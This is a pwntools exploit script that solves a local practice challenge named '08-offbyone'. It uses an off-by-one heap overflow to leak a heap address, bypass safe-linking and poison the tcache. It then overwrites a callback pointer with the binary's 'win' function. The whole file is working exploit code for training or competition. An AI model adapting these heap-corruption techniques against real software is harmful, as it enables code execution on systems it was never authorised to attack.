from pwn import*
p=process('../chals/08-offbyone/chal')
elf=ELF('../chals/08-offbyone/chal')
callback=elf.symbols['callback']
win=elf.symbols	['win']
def add(idx,size,data):
    p.sendlineafter(b'6 quit\n',b'1')
    p.sendlineafter(b'idx:',str(idx).encode())
    p.sendlineafter(b'size:',hex(size)[2:].encode())
    p.sendlineafter(b'content:',data)
def free(idx):
    p.sendlineafter(b'6 quit\n',b'2')
    p.sendlineafter(b'idx:',str(idx).encode())
def edit(idx,data):
    p.sendlineafter(b'6 quit\n',b'3')
    p.sendlineafter(b'idx:',str(idx).encode())
    p.sendlineafter(b'content:',data)
def show(idx):
    p.sendlineafter(b'6 quit\n',b'4')
    p.sendlineafter(b'idx:',str(idx).encode())
    return p.recvuntil(b'1 add\n')[:-6]
def trigger():
    p.sendlineafter(b'6 quit\n',b'5')
def quit():
    p.sendlineafter(b'6 quit\n',b'6')
add(0,0x28,b'a'*0x29)
add(1,0xf8,b'b'*0xf9)
for i in range (2,9):
    add(i,0xf8,b'c'*0xf9)
for i in range (2,9):
    free(i)
leak=show(2)
heap_shift=u64(leak.ljust(8,b'\x00'))
heap_base=heap_shift<<12
A_head=heap_base+0x2a0
add(9,0x17,b'c'*0x18)
add(8,0x17,b'd'*0x18)
free(9)
free(8)
target=0x404050
edit(8,p64(target^heap_shift)+b'\x00'*0x10)
edit(0,p64(A_head)+p64(A_head)+b'A'*0x10+p64(0x30)+b'\x00')
free(1)
add(9,0x17,b'x'*0x18)
add(9,0x17,b'A'*0x10+p64(win)[:3]+b'\x00'*5)
trigger()
p.interactive()
